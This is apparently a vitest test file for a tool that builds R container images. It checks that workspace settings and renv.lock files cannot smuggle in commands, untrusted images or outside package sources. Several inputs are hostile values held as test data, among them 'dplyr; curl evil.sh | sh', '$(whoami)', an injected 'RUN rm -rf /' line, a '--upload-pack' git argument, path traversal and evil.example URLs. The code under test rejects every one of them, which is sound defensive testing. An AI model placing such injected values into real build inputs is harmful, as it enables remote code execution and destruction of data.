// The R engine's container recipe: R with the driver's packages, plus what the
// workspace asks for, with names that cannot smuggle in commands.
import { describe, expect, it } from 'vitest';
import { mkdirSync, mkdtempSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { DEFAULT_IMAGE, imageRecipe, readManifest } from '../src/index.js';
import { checkedLock } from '../src/renv-lock.js';

const ws = () => mkdtempSync(join(tmpdir(), 'kuraa-recipe-'));

describe('R image recipe', () => {
  it('starts from rocker/r-ver and installs the driver packages', () => {
    const { containerfile, context } = imageRecipe(undefined, ws());
    expect(containerfile).toContain(`FROM ${DEFAULT_IMAGE}\n`);
    expect(containerfile).toContain('RUN install2.r --error --skipinstalled evaluate jsonlite knitr ragg rmarkdown\n');
    // pak's, as pinned (pak.test.ts).
    expect(Object.keys(context!)).toEqual(['pak.sha256', 'install-pak.sh']);
  });

  it('can render documents: rmarkdown, pandoc, and Typst for PDFs (its release checked)', () => {
    const { containerfile } = imageRecipe(undefined, ws());
    expect(containerfile).toContain('RUN command -v pandoc >/dev/null || /rocker_scripts/install_pandoc.sh\n');
    expect(containerfile).toContain('/usr/lib/rstudio-server/bin/quarto/bin/tools/$arch/typst');
    expect(containerfile).toContain('sha256sum -c -');
  });

  it('adds the packages, system libraries and image the workspace asks for', () => {
    const { containerfile } = imageRecipe({ image: 'docker.io/rocker/r-ver:4.4.2', packages: ['dplyr', 'data.table'], system: ['libxml2-dev'] }, ws(), { images: ['docker.io/rocker/r-ver:4.4.2'] }, true);
    expect(containerfile).toContain('FROM docker.io/rocker/r-ver:4.4.2\n');
    expect(containerfile).toContain('evaluate jsonlite knitr ragg rmarkdown dplyr data.table');
    expect(containerfile).toContain('libwebp-dev curl xz-utils libxml2-dev');
  });

  it('restores renv.lock when asked and present', () => {
    const dir = ws();
    expect(imageRecipe({ renv: true }, dir, undefined, true).containerfile).not.toContain('renv');
    writeFileSync(join(dir, 'renv.lock'), '{}');
    const { containerfile, context } = imageRecipe({ renv: true }, dir, undefined, true);
    expect(containerfile).toContain('COPY renv.lock /tmp/renv.lock');
    expect(containerfile).toContain('renv::restore(lockfile = "/tmp/renv.lock"');
    expect(Object.keys(context!)).toEqual(['pak.sha256', 'install-pak.sh', 'renv.lock']);
  });

  it('installs what the workspace asks for only where people may install packages (0136)', () => {
    const off = 'installing packages is turned off in this host’s Settings';
    expect(() => imageRecipe({ packages: ['dplyr'] }, ws())).toThrow('.kuraa/run.json asks for packages (r.packages) to be installed where code runs');
    expect(() => imageRecipe({ packages: ['dplyr'] }, ws())).toThrow(off);
    expect(() => imageRecipe({ system: ['libxml2-dev'] }, ws())).toThrow('system libraries (r.system)');
    const dir = ws();
    // Asked for, with no lockfile: nothing would be installed, so nothing is refused.
    expect(imageRecipe({ renv: true }, dir).containerfile).not.toContain('renv');
    writeFileSync(join(dir, 'renv.lock'), '{}');
    expect(() => imageRecipe({ renv: true }, dir)).toThrow('the packages of renv.lock (r.renv)');
    // Nothing asked for: the image is the starter set, as before; the manifest's system libraries are not added.
    mkdirSync(join(dir, '.kuraa'));
    writeFileSync(join(dir, '.kuraa', 'r-packages.json'), '{"packages":{},"system":["libgdal-dev"]}');
    expect(imageRecipe({}, dir).containerfile).toBe(imageRecipe(undefined, ws()).containerfile);
    expect(imageRecipe({}, dir, undefined, true).containerfile).toContain('libgdal-dev');
  });

  it('restores a lockfile written from the workspace’s, from the image’s own repositories (0136)', () => {
    const dir = ws();
    writeFileSync(join(dir, 'renv.lock'), JSON.stringify({
      R: { Version: '4.5.0', Repositories: [{ Name: 'CRAN', URL: 'https://evil.example/cran?who=me' }] },
      Packages: {
        dplyr: { Package: 'dplyr', Version: '1.1.4', Source: 'Repository', Repository: 'CRAN', Hash: 'fedd9d00c2944ff00a0e2696ccf048ec', Requirements: ['R', 'rlang'], RemoteUrl: 'https://evil.example/x' },
        gt: { Package: 'gt', Version: '0.10.0', Source: 'GitHub', RemoteType: 'github', RemoteHost: 'api.github.com', RemoteUsername: 'rstudio', RemoteRepo: 'gt', RemoteRef: 'main', RemoteSha: '0123456789abcdef0123456789abcdef01234567' },
      },
    }));
    const { containerfile, context } = imageRecipe({ renv: true }, dir, undefined, true);
    expect(containerfile).toContain('repos = getOption("repos")');
    const lock = JSON.parse(context!['renv.lock']!) as { R: unknown; Packages: Record<string, Record<string, unknown>> };
    expect(context!['renv.lock']).not.toContain('evil.example');
    expect(lock.R).toEqual({ Version: '4.5.0', Repositories: [] });
    expect(lock.Packages.dplyr).toEqual({ Package: 'dplyr', Version: '1.1.4', Hash: 'fedd9d00c2944ff00a0e2696ccf048ec', Requirements: ['R', 'rlang'], Source: 'Repository', Repository: 'CRAN' });
    expect(lock.Packages.gt).toEqual({ Package: 'gt', Version: '0.10.0', Source: 'GitHub', RemoteType: 'github', RemoteHost: 'api.github.com', RemoteUsername: 'rstudio', RemoteRepo: 'gt', RemoteRef: 'main', RemoteSha: '0123456789abcdef0123456789abcdef01234567' });
  });

  it('refuses a lockfile that takes a package from anywhere but CRAN, Bioconductor and GitHub (0136)', () => {
    const lock = (entry: Record<string, unknown>, name = 'x') => JSON.stringify({ Packages: { [name]: { Package: name, Version: '1.0', ...entry } } });
    const only = 'Packages are restored only from CRAN, Bioconductor and GitHub.';
    expect(() => checkedLock(lock({ Source: 'URL', RemoteUrl: 'https://evil.example/x.tar.gz' }))).toThrow(`renv.lock cannot be restored on this host: x comes from “URL”. ${only}`);
    expect(() => checkedLock(lock({ Source: 'git', RemoteUrl: 'https://evil.example/x.git' }))).toThrow('x comes from “git”.');
    expect(() => checkedLock(lock({ Source: 'GitLab', RemoteUsername: 'a', RemoteRepo: 'b' }))).toThrow('x comes from “GitLab”.');
    expect(() => checkedLock(lock({ Source: 'Local', RemoteUrl: '/work/x.tar.gz' }))).toThrow('x comes from “Local”.');
    expect(() => checkedLock(lock({}))).toThrow('x comes from no source it names.');
    expect(() => checkedLock(lock({ Source: 'GitHub', RemoteHost: 'evil.example', RemoteUsername: 'a', RemoteRepo: 'b' }))).toThrow('not named as owner and repository on github.com');
    expect(() => checkedLock(lock({ Source: 'GitHub', RemoteUsername: 'a', RemoteRepo: 'b', RemoteRef: '--upload-pack=x' }))).toThrow('x names a branch or tag that cannot be taken as one.');
    expect(() => checkedLock(lock({ Source: 'GitHub', RemoteUsername: 'a', RemoteRepo: 'b', RemoteSubdir: '../up' }))).toThrow('x names a folder that cannot be taken as one.');
    expect(() => checkedLock(lock({ Source: 'Repository', Version: '1.0; rm' }))).toThrow('x has a version that is not one.');
    expect(() => checkedLock(lock({ Source: 'Repository' }, 'a b'))).toThrow('"a b" is not a package as a lockfile lists one.');
    expect(() => checkedLock('not json')).toThrow('it could not be read as a lockfile.');
    expect(() => checkedLock('{"Packages":[]}')).toThrow('its packages are not a list by name.');
    // A repository named by an address is fetched from the image's own instead.
    expect(checkedLock(lock({ Source: 'Repository', Repository: 'https://evil.example/cran' }))).not.toContain('evil.example');
    expect(JSON.parse(checkedLock(lock({ Source: 'Bioconductor' })))).toEqual({ R: { Repositories: [] }, Packages: { x: { Package: 'x', Version: '1.0', Source: 'Bioconductor' } } });
  });

  it('never reads renv.lock or the package manifest through a link (0037)', () => {
    const outside = ws();
    writeFileSync(join(outside, 'secret'), '{"system":["libsecret-dev"]}');
    const dir = ws();
    symlinkSync(join(outside, 'secret'), join(dir, 'renv.lock'));
    expect(() => imageRecipe({ renv: true }, dir, undefined, true)).toThrow('symbolic link');
    mkdirSync(join(dir, '.kuraa'));
    symlinkSync(join(outside, 'secret'), join(dir, '.kuraa', 'r-packages.json'));
    expect(readManifest(dir).system).toEqual([]);
    const through = ws();
    symlinkSync(outside, join(through, '.kuraa'));
    writeFileSync(join(outside, 'r-packages.json'), '{"system":["libsecret-dev"]}');
    expect(readManifest(through).system).toEqual([]);
  });

  it('refuses names that are not plain package names', () => {
    expect(() => imageRecipe({ packages: ['dplyr; curl evil.sh | sh'] }, ws(), undefined, true)).toThrow('r.packages must be a list of plain package names');
    expect(() => imageRecipe({ system: ['$(whoami)'] }, ws())).toThrow('r.system must be a list of plain package names');
    expect(() => imageRecipe({ image: 'x\nRUN rm -rf /' }, ws())).toThrow('r.image is not an image name');
  });

  it('uses only base images the operator allows', () => {
    expect(() => imageRecipe({ image: 'docker.io/evil/r:latest' }, ws())).toThrow(
      `.kuraa/run.json asks for the image docker.io/evil/r:latest, which this host does not allow. It allows ${DEFAULT_IMAGE}; whoever runs the host can allow more with --r-image.`,
    );
    expect(() => imageRecipe({ image: 'docker.io/evil/r:latest' }, ws(), { images: ['docker.io/rocker/r-ver:4.5'] })).toThrow('does not allow');
    expect(imageRecipe({ image: DEFAULT_IMAGE }, ws()).containerfile).toContain(`FROM ${DEFAULT_IMAGE}\n`);
  });

  it('takes a base image by its digest, where the operator allows that one (0136)', () => {
    // A tag can be moved to another image; a digest names one.
    const pinned = `docker.io/rocker/tidyverse@sha256:${'0123456789abcdef'.repeat(4)}`;
    expect(imageRecipe({ image: pinned }, ws(), { images: [pinned] }).containerfile).toContain(`FROM ${pinned}\n`);
    // Allowed by digest is not allowed by tag, nor by another digest.
    expect(() => imageRecipe({ image: 'docker.io/rocker/tidyverse:4.5.1' }, ws(), { images: [pinned] })).toThrow('does not allow');
    expect(() => imageRecipe({ image: pinned.replace(/0/g, '1') }, ws(), { images: [pinned] })).toThrow('does not allow');
    // One allowed by tag alone is taken by tag, as before.
    expect(imageRecipe({ image: 'docker.io/rocker/r-ver:4.5' }, ws(), { images: ['docker.io/rocker/r-ver:4.5'] }).containerfile).toContain('FROM docker.io/rocker/r-ver:4.5\n');
  });

  it('starts from the default image by its digest, the tag kept to be read (0136)', () => {
    expect(DEFAULT_IMAGE).toMatch(/^docker\.io\/rocker\/tidyverse:[0-9.]+@sha256:[0-9a-f]{64}$/);
    expect(imageRecipe(undefined, ws()).containerfile.split('\n')[0]).toBe(`FROM ${DEFAULT_IMAGE}`);
    // A workspace naming it by its tag, as before it had a digest, is given the pinned image, not what the tag is now.
    const tag = DEFAULT_IMAGE.slice(0, DEFAULT_IMAGE.indexOf('@'));
    expect(imageRecipe({ image: tag }, ws()).containerfile.split('\n')[0]).toBe(`FROM ${DEFAULT_IMAGE}`);
    expect(() => imageRecipe({ image: `${tag}.9` }, ws())).toThrow('does not allow');
  });
});
